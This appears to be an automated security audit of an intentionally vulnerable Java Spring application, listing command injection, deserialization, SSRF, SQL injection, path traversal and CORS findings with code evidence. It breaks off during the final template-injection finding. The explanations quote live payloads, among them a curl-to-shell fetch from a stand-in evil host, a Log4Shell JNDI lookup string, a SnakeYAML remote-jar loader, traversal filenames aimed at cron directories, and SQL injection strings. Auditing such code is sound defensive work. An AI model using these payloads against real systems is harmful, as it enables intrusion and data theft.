
## src/main/java/org/joychou/RMI/Server.java

### [LOW] Unauthenticated Java RMI registry and remote object exposure
- **File**: `src/main/java/org/joychou/RMI/Server.java:19`
- **CWE**: CWE-306
- **Evidence**:
```
Hello stub = (Hello) UnicastRemoteObject.exportObject(obj, 0);
LocateRegistry.createRegistry(1099);
Registry registry = LocateRegistry.getRegistry();
registry.bind("Hello", stub);
```
- **Explanation**: The server exports a remote object and binds it to the default RMI registry on port 1099 without installing a SecurityManager, authentication, or authorization. Any reachable network client can locate the registry, look up "Hello", and invoke the methods exposed by the `Hello` interface (currently `sayHello()`, which returns a static string). This exposes the RMI surface to unauthenticated remote callers; it should be restricted to a trusted interface/network, placed behind authentication/authorization, or not exported.

## src/main/java/org/joychou/controller/CommandInject.java

### [CRITICAL] OS command injection via `filepath` parameter
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:27`
- **CWE**: CWE-78
- **Evidence**:
```
String[] cmdList = new String[]{"sh", "-c", "ls -la " + filepath};
```
- **Explanation**: The `filepath` request parameter is concatenated directly into a shell command string executed by `sh -c`. An attacker can supply `/tmp;cat /etc/passwd` (as shown in the endpoint's own doc comment) and the shell will run the injected command. The command's output is returned in the HTTP response body, giving the attacker direct read access to arbitrary files/system state and full arbitrary command execution on the server.

### [CRITICAL] OS command injection via attacker-controlled Host header
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:44`
- **CWE**: CWE-78
- **Evidence**:
```
String host = request.getHeader("host");
...
String[] cmdList = new String[]{"sh", "-c", "curl " + host};
```
- **Explanation**: The `Host` header is fully attacker-controlled and is interpolated into a shell command executed via `sh -c`. A request with `Host: evil.example;cat /etc/passwd` (the exact exploit is documented in the comment above the endpoint) causes the server to run arbitrary shell commands, with output returned in the response. This yields unauthenticated remote command execution and can also be used for SSRF/internal network probing via `curl`.

### [HIGH] OS command injection via `filepath` despite filter (unverified blacklist)
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:57`
- **CWE**: CWE-78
- **Evidence**:
```
String filterFilePath = SecurityUtil.cmdFilter(filepath);
if (null == filterFilePath) {
    return "Bad boy. I got u.";
}
String[] cmdList = new String[]{"sh", "-c", "ls -la " + filterFilePath};
```
- **Explanation**: The filtered value is only checked for null; it is still concatenated into `sh -c`. The filter implementation is not shown, but blacklist-style filters applied to shell syntax are inherently bypassable (e.g., alternative command separators, quoting, command substitution, newlines). Any input that passes the filter is concatenated into a shell string, so the endpoint retains the same injection pattern as the unfiltered `/codeinject` route. Until the filter is verified and the command is built without a shell (e.g., separate argv with no `sh -c`), this endpoint is not reliably safe.

## src/main/java/org/joychou/controller/Cors.java

### [HIGH] Reflected Origin with credentialed CORS (untrusted origins allowed)
- **File**: `src/main/java/org/joychou/controller/Cors.java:28`
- **CWE**: CWE-942
- **Evidence**:
```
String origin = request.getHeader("origin");
response.setHeader("Access-Control-Allow-Origin", origin); // set origin from header
response.setHeader("Access-Control-Allow-Credentials", "true");  // allow cookie
```
- **Explanation**: The endpoint copies the attacker-supplied `Origin` header verbatim into `Access-Control-Allow-Origin` and simultaneously enables `Access-Control-Allow-Credentials: true`. Any website in the world can issue credentialed cross-origin requests to this endpoint (cookies/session are sent) and read the response, since the browser will accept the reflected origin. The returned body contains user-identifying data (`{"name": "JoyChou", "phone": "18200001111"}`), so an attacker can exfiltrate authenticated/sensitive responses from the victim's browser. This is the classic CORS misconfiguration: reflecting arbitrary origins together with credentials defeats the same-origin policy.

### [LOW] Wildcard CORS on an endpoint returning data
- **File**: `src/main/java/org/joychou/controller/Cors.java:36`
- **CWE**: CWE-942
- **Evidence**:
```
response.setHeader("Access-Control-Allow-Origin", "*");
```
- **Explanation**: `Access-Control-Allow-Origin: *` permits any origin to read this response. Although `Allow-Credentials` is not set (so browsers will not send credentials), any third-party site can still fetch and read this endpoint's response cross-origin. If the endpoint ever returns authenticated or user-specific data, it will be exposed to arbitrary origins. The data returned here is currently static, so the practical impact is limited, but the configuration is permissive and unsafe.

## src/main/java/org/joychou/controller/Deserialize.java

### [CRITICAL] Insecure Java deserialization of attacker-controlled cookie data (RCE)
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:49`
- **CWE**: CWE-502
- **Evidence**:
```
        String rememberMe = cookie.getValue();
        byte[] decoded = Base64.getDecoder().decode(rememberMe);

        ByteArrayInputStream bytes = new ByteArrayInputStream(decoded);
        ObjectInputStream in = new ObjectInputStream(bytes);
        in.readObject();
        in.close();
```
- **Explanation**: The `/deserialize/rememberMe/vuln` endpoint reads an arbitrary `REMEMBER_ME_COOKIE` value, Base64-decodes it, and passes it to `ObjectInputStream.readObject()` with no filtering or allow-listing. An attacker can craft a serialized payload (e.g., a Commons-Collections-style gadget chain) and set it as the cookie, achieving arbitrary code execution / RCE in the application JVM. Base64 is only obfuscation, not protection.

### [CRITICAL] Jackson polymorphic deserialization with default typing enabled on untrusted input (RCE)
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:91`
- **CWE**: CWE-502
- **Evidence**:
```
    @RequestMapping("/jackson")
    public void Jackson(String payload) {
        ObjectMapper mapper = new ObjectMapper();
        mapper.enableDefaultTyping();
        try {
            Object obj = mapper.readValue(payload, Object.class);
            mapper.writeValueAsString(obj);
```
- **Explanation**: The `/deserialize/jackson` endpoint binds an attacker-controlled request parameter (`payload`) and deserializes it with `ObjectMapper.enableDefaultTyping()` and `readValue(payload, Object.class)`. Default typing causes Jackson to honor attacker-supplied class names and instantiate arbitrary classes from the JSON, enabling gadget-chain deserialization (RCE). `Object.class` as the target type removes any type restriction. No allow-list, disabling of default typing, or input validation is applied.

### [LOW] Stack trace written to logs/response via printStackTrace
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:96`
- **CWE**: CWE-209
- **Evidence**:
```
        } catch (IOException e) {
            e.printStackTrace();
        }
```
- **Explanation**: Exceptions are dumped via `printStackTrace()`, leaking internal class names, package paths, and stack frames to the server log/response. This aids attackers in crafting targeted deserialization payloads. It is minor on its own but compounding with the two deserialization flaws above.

## src/main/java/org/joychou/controller/Fastjson.java

### [CRITICAL] Unsafe Fastjson auto-type deserialization (RCE) via `/fastjson/deserialize`
- **File**: `src/main/java/org/joychou/controller/Fastjson.java:23`
- **CWE**: CWE-502 (Deserialization of Untrusted Data)
- **Evidence**:
```java
JSONObject ob = JSON.parseObject(params);
return ob.get("name").toString();
```
- **Explanation**: `JSON.parseObject(params)` is called with no `Feature` restrictions, so Fastjson enables auto-type (`@type`) handling by default. An unauthenticated attacker can POST a JSON body containing a `@type` field and a gadget payload (e.g., the `com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl` chain embedded in this same file's `main` method) to `/fastjson/deserialize` and achieve arbitrary code execution in the application's JVM. The `main` method at line 33 demonstrates this with a working exploit payload (`_bytecodes`, `_name`, `_outputProperties` gadget) parsed with only `Feature.SupportNonPublicField`, which does not disable auto-type. This is the well-known Fastjson auto-type RCE (CVE-2017-18349 / CVE-2018-11307 class).

### [LOW] Hardcoded working exploit payload in source
- **File**: `src/main/java/org/joychou/controller/Fastjson.java:32`
- **CWE**: CWE-798 (Use of Hard-coded Credentials — analogous: hardcoded weaponized payload)
- **Evidence**:
```java
String payload = "{\"@type\":\"com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl\", \"_bytecodes\": [\"yv66vgAAADEAOAoAAwAiBwA2BwAlBwAmAQAQc2VyaWFsVmVyc2lvblVJRAEAAUoBAA1...\"], ...}";
JSON.parseObject(payload, Feature.SupportNonPublicField);
```
- **Explanation**: The `main` method embeds a complete, functional deserialization exploit payload (base64-encoded bytecodes for a `TemplatesImpl` gadget that opens a calculator). Anyone executing this class (or copying the payload) can trigger RCE. It should be removed; the endpoint itself should be fixed by disabling auto-type (e.g., `JSON.parseObject(params, Feature.DisableAutoType)`) or by not using Fastjson's auto-type at all.

### [LOW] Exception details returned to client
- **File**: `src/main/java/org/joychou/controller/Fastjson.java:26`
- **CWE**: CWE-209 (Generation of Error Message Containing Sensitive Information)
- **Evidence**:
```java
} catch (Exception e) {
    return e.toString();
}
```
- **Explanation**: The raw exception string (class name, message, sometimes internal details) is returned to the caller, leaking stack/implementation details that can aid further exploitation. It should return a generic error message instead.

## src/main/java/org/joychou/controller/FileUpload.java

### [CRITICAL] Arbitrary file upload with path traversal (unrestricted write to any path)
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:62`
- **CWE**: CWE-22 (Path Traversal) / CWE-434 (Unrestricted Upload of File with Dangerous Type)
- **Evidence**:
```java
byte[] bytes = file.getBytes();
Path path = Paths.get(UPLOADED_FOLDER + file.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: `file.getOriginalFilename()` is attacker-controlled and is concatenated directly onto `/tmp/` with no sanitization, no allowlist of extensions, and no content validation (unlike the picture endpoint). An attacker can submit a filename like `../../../../etc/cron.d/evil.sh` (or any writable path) and arbitrary bytes, causing the server to write the file to an arbitrary location on disk. Since the file is written with attacker-chosen content and name, this is an arbitrary file write — e.g., overwriting/dropping files in web roots, cron directories, or other writable locations. The `/file/upload` endpoint is also unauthenticated, so anyone can trigger it.

### [HIGH] Path traversal in the picture-upload endpoint (arbitrary file write + arbitrary file delete)
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:144`
- **CWE**: CWE-22 (Path Traversal)
- **Evidence**:
```java
String fileName = multifile.getOriginalFilename();
String Suffix = fileName.substring(fileName.lastIndexOf("."));
String filePath = UPLOADED_FOLDER + fileName;
...
Path path = Paths.get(UPLOADED_FOLDER + multifile.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: The suffix whitelist (`.jpg`/`.png`/...) is checked against the substring after the last `.`, but the filename itself is never sanitized. A filename such as `../../etc/cron.d/evil.jpg` yields suffix `.jpg` (passes the check), a client-controlled MIME type that is not in the blacklist, and a valid image body (passes the `ImageIO.read` check), so the file is written to `/etc/cron.d/evil.jpg`. Because the write happens after the image-content validation, the attacker can place a valid image at an arbitrary attacker-chosen path/name. Additionally, the failure branches call `deleteFile(filePath)` (lines 107, 125, 136, 148) with the same unsanitized `filePath`, allowing deletion of arbitrary files whose names end in an image suffix (e.g. `../../some/dir/target.jpg`).

### [LOW] Shared mutable static `randomFilePath` used for temp-file lifecycle
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:36`
- **CWE**: CWE-362 (Concurrent Execution / Race Condition)
- **Evidence**:
```java
private static String randomFilePath = "";
...
randomFilePath = UPLOADED_FOLDER + uuid + suffix;
...
boolean isImageFlag = isImage(excelFile);
deleteFile(randomFilePath);
```
- **Explanation**: `randomFilePath` is a static field mutated on every upload. Under concurrent requests, request A's temp file can be deleted by request B (or vice versa), and a failed `convert()` (e.g. `createNewFile()` returning false) leaves `randomFilePath` pointing at a file that may not exist or belongs to another request. This is a cross-request integrity/availability flaw (temp-file mishandling) rather than a direct exploit, but it undermines the cleanup logic of the picture endpoint.

_No vulnerabilities found._

## src/main/java/org/joychou/controller/Jwt.java

### [HIGH] Authentication cookie set without HttpOnly flag
- **File**: `src/main/java/org/joychou/controller/Jwt.java:40-45`
- **CWE**: CWE-1004 (Sensitive Cookie Without HttpOnly Flag)
- **Evidence**:
```
          Cookie cookie = new Cookie(COOKIE_NAME, token);

          cookie.setMaxAge(86400);    // 1 DAY
          cookie.setPath("/");
          cookie.setSecure(true);
          response.addCookie(cookie);
```
- **Explanation**: The JWT auth token is stored in the `USER_COOKIE` cookie, but `cookie.setHttpOnly(true)` is never called. Any JavaScript running in the application's origin (e.g., via an XSS vulnerability elsewhere in the app) can read `document.cookie` and exfiltrate the token, allowing the attacker to replay it and impersonate the logged-in user. The `Secure` flag is set but HttpOnly is not, leaving the session token exposed to client-side script.

### [MEDIUM] Authentication cookie set without SameSite attribute
- **File**: `src/main/java/org/joychou/controller/Jwt.java:40-45`
- **CWE**: CWE-352 (Cross-Site Request Forgery)
- **Evidence**:
```
          Cookie cookie = new Cookie(COOKIE_NAME, token);

          cookie.setMaxAge(86400);    // 1 DAY
          cookie.setPath("/");
          cookie.setSecure(true);
          response.addCookie(cookie);
```
- **Explanation**: No `SameSite` attribute is set on the session cookie (`SameSite=Lax`/`Strict`). In browsers that default to `SameSite=Lax` the risk is reduced, but the code does not enforce it, so the cookie can be sent on cross-site requests in contexts where the browser default permits it (e.g., older browsers or `SameSite=None` defaults). Authenticated endpoints protected only by this cookie are therefore exposed to CSRF. Additionally, the cookie is a 1-day persistent token with no rotation on use, widening the impact of any CSRF/token theft.

_No vulnerabilities found._

## src/main/java/org/joychou/controller/Log4j.java

### [SEVERITY] CRITICAL Log4j JNDI injection via untrusted input (Log4Shell)
- **File**: `src/main/java/org/joychou/controller/Log4j.java:20`
- **CWE**: CWE-917
- **Evidence**:
```
@RequestMapping(value = "/log4j")
public String log4j(String token) {
    logger.error(token);
    return token;
}
```
- **Explanation**: The `token` request parameter is attacker-controlled and is passed directly as the message to a Log4j 2.x `Logger`. With a vulnerable Log4j version, the message is processed through Log4j's lookup substitution, so a value such as `${jndi:ldap://attacker.example:1389/0iun75}` (as shown in the code's own comment and `main()`) triggers an outbound JNDI lookup. An attacker can use this to perform SSRF, exfiltrate data, or — via LDAP/RMI/JNDI chains — achieve remote code execution and read arbitrary internal resources. The endpoint is unauthenticated, so any remote client can trigger it. The only reliable fix is updating to a patched Log4j version (and, defense-in-depth, never logging raw untrusted input / using parameterized logging).

Note: the hardcoded PoC in `main()` (line 26) is the same vulnerable pattern but is not independently exploitable beyond what the endpoint already exposes; it is not reported as a separate issue.

## src/main/java/org/joychou/controller/PathTraversal.java

### [HIGH] Unauthenticated arbitrary file read via path traversal (`/path_traversal/vul`)
- **File**: `src/main/java/org/joychou/controller/PathTraversal.java:24`
- **CWE**: CWE-22 (Improper Limitation of a Pathname to a Restricted Directory)
- **Evidence**:
```java
@GetMapping("/path_traversal/vul")
public String getImage(String filepath) throws IOException {
    return getImgBase64(filepath);
}
```
```java
File f = new File(imgFile);
if (f.exists() && !f.isDirectory()) {
    byte[] data = Files.readAllBytes(Paths.get(imgFile));
    return new String(Base64.encodeBase64(data));
}
```
- **Explanation**: The endpoint takes a client-controlled `filepath` parameter and passes it straight to `Files.readAllBytes(Paths.get(imgFile))` with no validation, normalization, or allowlist. An unauthenticated attacker can request `/path_traversal/vul?filepath=../../../../../etc/passwd` (or an absolute path such as `/etc/passwd`, `/proc/self/environ`, application config files, keystores, etc.) and receive the file contents base64-encoded in the HTTP response. This yields arbitrary file disclosure of any file readable by the application process, including secrets and credentials.

### [MEDIUM] "Secure" endpoint discards the sanitized path and still uses the raw user input
- **File**: `src/main/java/org/joychou/controller/PathTraversal.java:31`
- **CWE**: CWE-22 (Improper Limitation of a Pathname to a Restricted Directory)
- **Evidence**:
```java
if (SecurityUtil.pathFilter(filepath) == null) {
    logger.info("Illegal file path: " + filepath);
    return "Bad boy. Illegal file path.";
}
return getImgBase64(filepath);
```
- **Explanation**: `SecurityUtil.pathFilter(filepath)` is invoked only as a null-check; its return value (the filtered/normalized path) is never used. The original, unsanitized `filepath` is passed to `getImgBase64(...)`. If `pathFilter` returns a cleaned-up path for traversal-containing input (rather than `null`), the endpoint will happily read the original attacker-supplied path anyway. The protection therefore depends entirely on `pathFilter` returning `null` for every dangerous input, which is not guaranteed and is not enforced by this code. The filtered result should be assigned to a variable and used for the file read, and the check should be based on a canonicalized path being confined to an allowed base directory.

## src/main/java/org/joychou/controller/QLExpress.java

### [CRITICAL] Unrestricted expression execution leading to remote code execution (`/vuln1`)
- **File**: `src/main/java/org/joychou/controller/QLExpress.java:26`
- **CWE**: CWE-94 (Improper Control of Generation of Code — expression language injection)
- **Evidence**:
```java
@RequestMapping("/vuln1")
public String vuln1(HttpServletRequest req) throws Exception{
    String express = WebUtils.getRequestBody(req);
    System.out.println(express);
    ExpressRunner runner = new ExpressRunner();
    DefaultContext<String, Object> context = new DefaultContext<String, Object>();
    Object r = runner.execute(express, context, null, true, false);
    System.out.println(r);
    return r.toString();
}
```
- **Explanation**: The endpoint is unauthenticated and passes the raw, attacker-controlled request body straight into `ExpressRunner.execute(...)` with no method allowlist and no security-risk restrictions (`QLExpressRunStrategy.setForbidInvokeSecurityRiskMethods(true)` is only called in `/sec`, not here, and even then it is global static state that is never reset/scoped). The class javadoc documents the intended attack: `classLoader = new java.net.URLClassLoader([new java.net.URL(url)]); classLoader.loadClass('Hello').newInstance();` — i.e., an attacker can load and instantiate a remote class from an attacker-controlled URL (`http://sb.dog:8888/`), achieving arbitrary code execution / RCE on the server.

### [LOW] User-controlled data written to stdout without sanitization (log injection)
- **File**: `src/main/java/org/joychou/controller/QLExpress.java:23`
- **CWE**: CWE-117 (Improper Output Neutralization for Logs)
- **Evidence**:
```java
String express = WebUtils.getRequestBody(req);
System.out.println(express);
```
- **Explanation**: The raw request body is printed to stdout/logs. Newlines or control characters in the body can forge log entries (e.g., fake "request succeeded" lines, spoofed audit trails), which can be used to obscure or misrepresent activity in the logs.

## src/main/java/org/joychou/controller/Rce.java

### [CRITICAL] OS command injection via Runtime.exec
- **File**: `src/main/java/org/joychou/controller/Rce.java:36`
- **CWE**: CWE-78
- **Evidence**:
```
@GetMapping("/runtime/exec")
public String CommandExec(String cmd) {
    Runtime run = Runtime.getRuntime();
    ...
    Process p = run.exec(cmd);
```
- **Explanation**: The `cmd` request parameter is passed directly to `Runtime.exec()`, so any unauthenticated HTTP client can execute arbitrary commands in the server's JVM context (e.g. `/rce/runtime/exec?cmd=id` or `cmd=curl evil.example/x.sh|sh`). Output is returned in the response body, enabling full remote command execution and data exfiltration.

### [CRITICAL] OS command injection via ProcessBuilder with shell
- **File**: `src/main/java/org/joychou/controller/Rce.java:68`
- **CWE**: CWE-78
- **Evidence**:
```
String[] arrCmd = {"/bin/sh", "-c", cmd};
ProcessBuilder processBuilder = new ProcessBuilder(arrCmd);
```
- **Explanation**: The attacker-controlled `cmd` is passed to `/bin/sh -c`, giving unrestricted shell command execution. The endpoint is unauthenticated and returns command output, so an attacker can run arbitrary shell commands and read results.

### [CRITICAL] Arbitrary remote code execution via GroovyShell
- **File**: `src/main/java/org/joychou/controller/Rce.java:129`
- **CWE**: CWE-94
- **Evidence**:
```
@GetMapping("groovy")
public void groovyshell(String content) {
    GroovyShell groovyShell = new GroovyShell();
    groovyShell.evaluate(content);
}
```
- **Explanation**: The `content` parameter is evaluated as Groovy code by an unauthenticated endpoint. An attacker can pass arbitrary Groovy expressions (e.g. `"open -a Calculator".execute()`) to achieve full JVM/host code execution, including file access and outbound network calls.

### [CRITICAL] Unsafe SnakeYAML deserialization (arbitrary object instantiation)
- **File**: `src/main/java/org/joychou/controller/Rce.java:112`
- **CWE**: CWE-502
- **Evidence**:
```
@GetMapping("/vuln/yarm")
public void yarm(String content) {
    Yaml y = new Yaml();
    y.load(content);
}
```
- **Explanation**: `new Yaml()` uses the default (unsafe) constructor, so `y.load(content)` instantiates arbitrary Java objects from attacker-controlled YAML. A payload such as `!!javax.script.ScriptEngineManager [[!!java.net.URLClassLoader [[!!java.net.URL ["http://attacker/payload.jar"]]]]]` (as documented in the code's own POC) leads to remote code execution. Note the sibling endpoint `/sec/yarm` correctly uses `SafeConstructor` and is not vulnerable.

### [CRITICAL] Remote code execution / SSRF via untrusted script engine load
- **File**: `src/main/java/org/joychou/controller/Rce.java:99`
- **CWE**: CWE-94
- **Evidence**:
```
ScriptEngine engine = new ScriptEngineManager().getEngineByName("js");
Bindings bindings = engine.getBindings(ScriptContext.ENGINE_SCOPE);
String cmd = String.format("load(\"%s\")", jsurl);
engine.eval(cmd, bindings);
```
- **Explanation**: The `jsurl` parameter is interpolated into a `load()` call, causing the server to fetch and execute JavaScript from an attacker-controlled URL (e.g. `/rce/jscmd?jsurl=http://attacker/zz.js`). The remote script can run arbitrary JS with access to the JVM (e.g. `java.lang.Runtime.getRuntime().exec(...)`), yielding full RCE. It is also an SSRF primitive (the server fetches arbitrary URLs), and because the value is embedded in a double-quoted string, a `"` in `jsurl` can break out of the string literal and inject arbitrary JS directly.

## src/main/java/org/joychou/controller/SQLI.java

### [CRITICAL] SQL injection via string concatenation (JDBC)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:65`
- **CWE**: CWE-89
- **Evidence**:
```
Statement statement = con.createStatement();
String sql = "select * from users where username = '" + username + "'";
logger.info(sql);
ResultSet rs = statement.executeQuery(sql);
```
- **Explanation**: The `username` request parameter is concatenated directly into the SQL string and executed via a plain `Statement`. An unauthenticated attacker can pass a payload such as `joychou' or '1'='1` (or `' OR '1'='1`) to bypass the WHERE clause and dump the entire `users` table, including passwords, which are then returned in the HTTP response (lines 69-75). This yields full read access to the database.

### [CRITICAL] SQL injection via string concatenation despite PreparedStatement
- **File**: `src/main/java/org/joychou/controller/SQLI.java:149`
- **CWE**: CWE-89
- **Evidence**:
```
String sql = "select * from users where username = '" + username + "'";
PreparedStatement st = con.prepareStatement(sql);
```
- **Explanation**: The user input is concatenated into the SQL string *before* it is prepared, so `PreparedStatement` provides no protection. The documented payload `username=joychou' or 'a'='a` yields `select * from users where username = 'joychou' or 'a'='a'`, dumping all usernames and passwords. The `PreparedStatement` is only a false sense of security.

### [HIGH] SQL injection via unsanitized input to vulnerable MyBatis mapper (vuln01)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:183`
- **CWE**: CWE-89
- **Evidence**:
```
@GetMapping("/mybatis/vuln01")
public List<User> mybatisVuln01(@RequestParam("username") String username) {
    return userMapper.findByUserNameVuln01(username);
}
```
- **Explanation**: The raw `username` parameter is passed straight into `findByUserNameVuln01`, which the class documentation and payload example (`username=joychou' or '1'='1` → `select * from users where username = 'joychou' or '1'='1'`) explicitly identify as a vulnerable query. An attacker can inject SQL to bypass the filter and read the `users` table. The controller performs no validation or escaping.

### [HIGH] SQL injection via unsanitized input to vulnerable MyBatis mapper (vuln02)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:193`
- **CWE**: CWE-89
- **Evidence**:
```
@GetMapping("/mybatis/vuln02")
public List<User> mybatisVuln02(@RequestParam("username") String username) {
    return userMapper.findByUserNameVuln02(username);
}
```
- **Explanation**: Same pattern as vuln01. The documented payload `username=joychou' or '1'='1` produces `select * from users where username like '%joychou' or '1'='1%'`, which returns all rows. No sanitization is applied before the value reaches the mapper.

### [HIGH] SQL injection via unsanitized ORDER BY parameter (vuln03)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:203`
- **CWE**: CWE-89
- **Evidence**:
```
@GetMapping("/mybatis/orderby/vuln03")
public List<User> mybatisVuln03(@RequestParam("sort") String sort) {
    return userMapper.findByUserNameVuln03(sort);
}
```
- **Explanation**: The `sort` parameter is passed unfiltered into `findByUserNameVuln03`, whose documented payload `sort=id desc--` yields `select * from users order by id desc-- asc`. An attacker can inject arbitrary SQL into the ORDER BY clause (e.g., to exfiltrate data or alter query semantics).

### [HIGH] Unauthenticated credential disclosure (passwords returned in HTTP response)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:113`
- **CWE**: CWE-200
- **Evidence**:
```
while (rs.next()) {
    String res_name = rs.getString("username");
    String res_pwd = rs.getString("password");
    String info = String.format("%s: %s\n", res_name, res_pwd);
    result.append(info);
    logger.info(info);
}
```
- **Explanation**: The `/sqli/jdbc/sec` endpoint (and the other JDBC endpoints with the identical block) returns the plaintext `password` column of any matching user to any unauthenticated caller, and also writes the credentials to application logs (`logger.info(info)`). An attacker who knows a username can retrieve its password directly from the response, and log files become a credential store.

### [MEDIUM] Vulnerable MyBatis endpoints exposed without authentication or authorization
- **File**: `src/main/java/org/joychou/controller/SQLI.java:26`
- **CWE**: CWE-284
- **Evidence**:
```
@SuppressWarnings("Duplicates")
@RestController
@RequestMapping("/sqli")
public class SQLI {
```
- **Explanation**: The entire controller is mapped with no `@PreAuthorize`, authentication filter, or access restriction, and each endpoint returns user records (including passwords via the JDBC endpoints). Any anonymous client can reach every `/sqli/*` route and read user data.

## src/main/java/org/joychou/controller/SSRF.java

### [CRITICAL] Unauthenticated SSRF with file:// read via /ssrf/urlConnection/vuln
- **File**: `src/main/java/org/joychou/controller/SSRF.java:44`
- **CWE**: CWE-918
- **Evidence**:
```
@RequestMapping(value = "/urlConnection/vuln", method = {RequestMethod.POST, RequestMethod.GET})
public String URLConnectionVuln(String url) {
    return HttpUtils.URLConnection(url);
}
```
- **Explanation**: The endpoint passes the attacker-controlled `url` straight to `HttpUtils.URLConnection()` with no protocol allow-list and no `SecurityUtil.startSSRFHook()` guard. Per the javadoc, `file`, `ftp`, `mailto`, `jar`, `netdoc` and `http(s)` schemes are all supported, so an attacker can read arbitrary local files (e.g. `?url=file:///etc/passwd`) or reach internal services, and the response content is returned to the caller.

### [CRITICAL] Unauthenticated SSRF / arbitrary file read via /ssrf/openStream
- **File**: `src/main/java/org/joychou/controller/SSRF.java:118`
- **CWE**: CWE-918
- **Evidence**:
```
URL u = new URL(url);
...
inputStream = u.openStream(); // send request
```
- **Explanation**: The endpoint opens any attacker-supplied URL with no validation and streams the result to the response body (e.g. `?url=file:///etc/passwd`). This yields arbitrary local file disclosure and internal network access, and the response is written directly to the HTTP client.

### [CRITICAL] Unauthenticated SSRF via /ssrf/HttpURLConnection/vuln
- **File**: `src/main/java/org/joychou/controller/SSRF.java:87`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/HttpURLConnection/vuln")
public String httpURLConnectionVuln(@RequestParam String url) {
    return HttpUtils.HttpURLConnection(url);
}
```
- **Explanation**: No protocol check and no SSRF hook; the attacker-controlled URL is fetched server-side and the response returned, enabling SSRF to internal hosts and non-HTTP protocols.

### [CRITICAL] Unauthenticated SSRF via /ssrf/HttpSyncClients/vuln
- **File**: `src/main/java/org/joychou/controller/SSRF.java:265`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/HttpSyncClients/vuln")
public String HttpSyncClients(@RequestParam("url") String url) {
    return HttpUtils.HttpAsyncClients(url);
}
```
- **Explanation**: The endpoint forwards the unvalidated user-supplied URL to the async HTTP client with no guard, allowing server-side requests to arbitrary/internal destinations.

### [CRITICAL] Unauthenticated SSRF via /ssrf/restTemplate/vuln1 and /ssrf/restTemplate/vuln2
- **File**: `src/main/java/org/joychou/controller/SSRF.java:277`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/restTemplate/vuln1")
public String RestTemplateUrlBanRedirects(String url){
    HttpHeaders headers = new HttpHeaders();
    headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
    return httpService.RequestHttpBanRedirects(url, headers);
}

@GetMapping("/restTemplate/vuln2")
public String RestTemplateUrl(String url){
    HttpHeaders headers = new HttpHeaders();
    headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
    return httpService.RequestHttp(url, headers);
}
```
- **Explanation**: Both endpoints pass the raw user-supplied URL to RestTemplate-based services with no validation or hook. An attacker can make the server issue requests to internal services/metadata endpoints and read the responses.

### [HIGH] Unauthenticated SSRF via /ssrf/hutool/vuln
- **File**: `src/main/java/org/joychou/controller/SSRF.java:298`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/hutool/vuln")
public String hutoolHttp(String url){
    return HttpUtil.get(url);
}
```
- **Explanation**: `HttpUtil.get(url)` is invoked with an unvalidated URL, so any protocol/host reachable from the server (including internal networks) is fetched and the body returned to the caller.

### [HIGH] DNS-rebinding SSRF bypass and JVM-global state mutation via /ssrf/dnsrebind/vuln
- **File**: `src/main/java/org/joychou/controller/SSRF.java:308`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/dnsrebind/vuln")
public String DnsRebind(String url) {
    java.security.Security.setProperty("networkaddress.cache.negative.ttl" , "0");
    if (!SecurityUtil.checkSSRFWithoutRedirect(url)) {
        return "Dangerous url";
    }
    return HttpUtil.get(url);
}
```
- **Explanation**: The endpoint disables negative DNS caching for the whole JVM (`networkaddress.cache.negative.ttl=0`) and then only applies `checkSSRFWithoutRedirect` — a check that does not follow redirects and therefore does not re-validate the actual connection target. An attacker controlling a DNS name can return a public IP at check time and an internal IP at connect time (DNS rebinding), defeating the check and reaching internal services. The global property also degrades DNS caching for the entire application.

### [HIGH] Unauthenticated SSRF via /ssrf/Jsoup/sec and /ssrf/IOUtils/sec and /ssrf/ImageIO/sec (hook-only protection, no protocol/IP allow-list)
- **File**: `src/main/java/org/joychou/controller/SSRF.java:227`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/Jsoup/sec")
public String Jsoup(@RequestParam String url) {
    try {
        SecurityUtil.startSSRFHook();
        return HttpUtils.Jsoup(url);
    } catch (SSRFException | IOException e) {
        return e.getMessage();
    } finally {
        SecurityUtil.stopSSRFHook();
    }
}
```
- **Explanation**: These "sec" endpoints rely solely on the `startSSRFHook()`/`stopSSRFHook()` guard with no explicit protocol allow-list (unlike `/urlConnection/sec`, which also calls `SecurityUtil.isHttp(url)`). Any URL scheme or host not blocked by the hook is fetched server-side and returned, so the protection depends entirely on the hook's completeness and is bypassable for schemes it does not cover.

## src/main/java/org/joychou/controller/SSTI.java

### [CRITICAL] Server-Side Template Injection via unsanitized Velocity template parameter

- **File**: `src/main/java/org/joychou/controller/SSTI.java:37`
- **CWE**: CWE-1336 (Improper Neutralization of Special Elements used in a Template Engine) — with code-injection impact (CWE-94)
- **Evidence**:
```java
@GetMapping("/velocity")
public void velocity(String template) {
    Velocity.init();
    ...
    Velocity.evaluate(context, swOut, "test", template);
}
```
